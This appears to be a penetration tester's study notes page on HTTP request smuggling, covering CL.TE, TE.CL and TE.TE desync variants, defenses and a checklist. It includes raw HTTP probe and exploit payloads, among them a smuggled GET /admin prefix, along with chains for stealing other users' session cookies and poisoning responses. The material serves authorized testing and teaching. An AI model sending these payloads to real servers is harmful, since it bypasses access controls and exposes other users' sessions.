# 🚬 HTTP Request Smuggling
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** A front-end (proxy/LB/CDN) and back-end disagree on where one request ends — you smuggle a second request inside the first.
>
> **FLOW:** DETECT DESYNC (CL.TE / TE.CL / TE.TE) → CONFIRM via TIMING → SMUGGLE PREFIX → POISON NEXT USER
>
> **PRIMARY CHECKS:** conflicting `Content-Length` vs `Transfer-Encoding` headers
>
> **GOAL:** Bypass front-end controls, poison other users' requests/responses, steal data, mass XSS.

---

## 🎯 OBJECTIVE

When two servers parse request boundaries differently, the leftover bytes of your request get prepended to the **next** visitor's request. That lets you bypass front-end access controls, capture other users' requests (including their cookies), and turn one request into an attack on everyone behind the same connection.

---

# 🧬 01 — THE VARIANTS

| Variant | Front-end uses | Back-end uses |
|---|---|---|
| **CL.TE** | `Content-Length` | `Transfer-Encoding` |
| **TE.CL** | `Transfer-Encoding` | `Content-Length` |
| **TE.TE** | both (one is obfuscated → one ignores it) | — |

> [!TIP]
> Modern HTTP/2 downgrade smuggling (**H2.CL / H2.TE**) is now common — test with Burp's **HTTP Request Smuggler** extension, which automates detection.

---

# 🔎 02 — DETECTION (timing method)

> [!CHECK]
> A CL.TE probe that makes the back-end wait for more body → measurable delay confirms desync. Always test with "Update Content-Length" off in Repeater, and use HTTP/1.1 with a reused connection.

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding: chunked

1
A
X
```

---

# 💥 03 — EXPLOITATION

## CL.TE — smuggle a prefix
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 49
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-Ignore: X
```
Front-end sees CL=49 (one request); back-end stops at the `0` chunk and treats `GET /admin...` as the start of the **next** request → prepended to the next user (or your own follow-up).

## TE.CL
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding: chunked

5c
GPOST / HTTP/1.1
...
0

```

## Impact chains
```text
- Bypass front-end auth/WAF → reach /admin on the back-end
- Capture another user's request → steal their session cookie
- Response queue poisoning → serve attacker content to victims
- Reflected XSS → stored-grade mass exploitation
- Web cache poisoning amplification
```

> [!WARNING]
> Request smuggling is **stateful and disruptive** — you can break the connection for real users. Only test with authorization; expect to retry as proxies reset connections.

---

# 🧪 04 — VERIFICATION

> [!SUCCESS]
> A follow-up normal request returns the response to your **smuggled** request (e.g. `/admin` content), or two requests in a burst show the prefix bleeding into the second. Burp HTTP Request Smuggler reports a confirmed desync.

---

# 🛡️ 05 — DEFENSE

| Control | Why |
|---|---|
| Normalize/reject ambiguous requests | Front-end rejects both CL+TE present |
| HTTP/2 end-to-end (no downgrade) | Removes the parsing-ambiguity surface |
| Same server software/config | Front- and back-end parse identically |
| Disable connection reuse to back-end | Limits cross-request bleed |

---

# ⚡ 06 — QUICK REFERENCE

| Variant | Setup |
|---|---|
| CL.TE | FE=Content-Length, BE=Transfer-Encoding |
| TE.CL | FE=Transfer-Encoding, BE=Content-Length |
| TE.TE | obfuscate one `Transfer-Encoding` header |
| Tooling | Burp **HTTP Request Smuggler**, Repeater (CL off) |

---

# 🧠 07 — MUST REMEMBER

> [!ABSTRACT]
> **It's a disagreement about where a request ends, exploited to prepend bytes onto the next victim's request.** Detect with a timing probe, confirm with the smuggler extension, then chain to front-end-control bypass, session capture, or response-queue poisoning. It's powerful but **disruptive and stateful** — authorized testing only, and be ready to retry.

---

# 🧰 OPERATOR ARSENAL

### Detection (Burp Repeater, "Update Content-Length" OFF)
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding: chunked

1
A
X
```
### CL.TE prefix (bypass front-end → reach /admin on back-end)
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 49
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-Ignore: X
```
### Tooling
```text
Burp extension: HTTP Request Smuggler (Smuggle probe → auto-detect CL.TE/TE.CL/TE.TE/H2)
smuggler.py -u https://target        # standalone detector
```
> [!WARNING] Stateful & disruptive — authorized testing only; retry, proxies reset connections.

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Detected desync via timing probe (CL off in Repeater)
> - [ ] Confirmed variant (CL.TE / TE.CL / TE.TE / H2.*)
> - [ ] Smuggled prefix → front-end control bypass (/admin)
> - [ ] Escalated: capture other users' requests / response-queue poisoning
> - [ ] Documented impact without disrupting production users

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
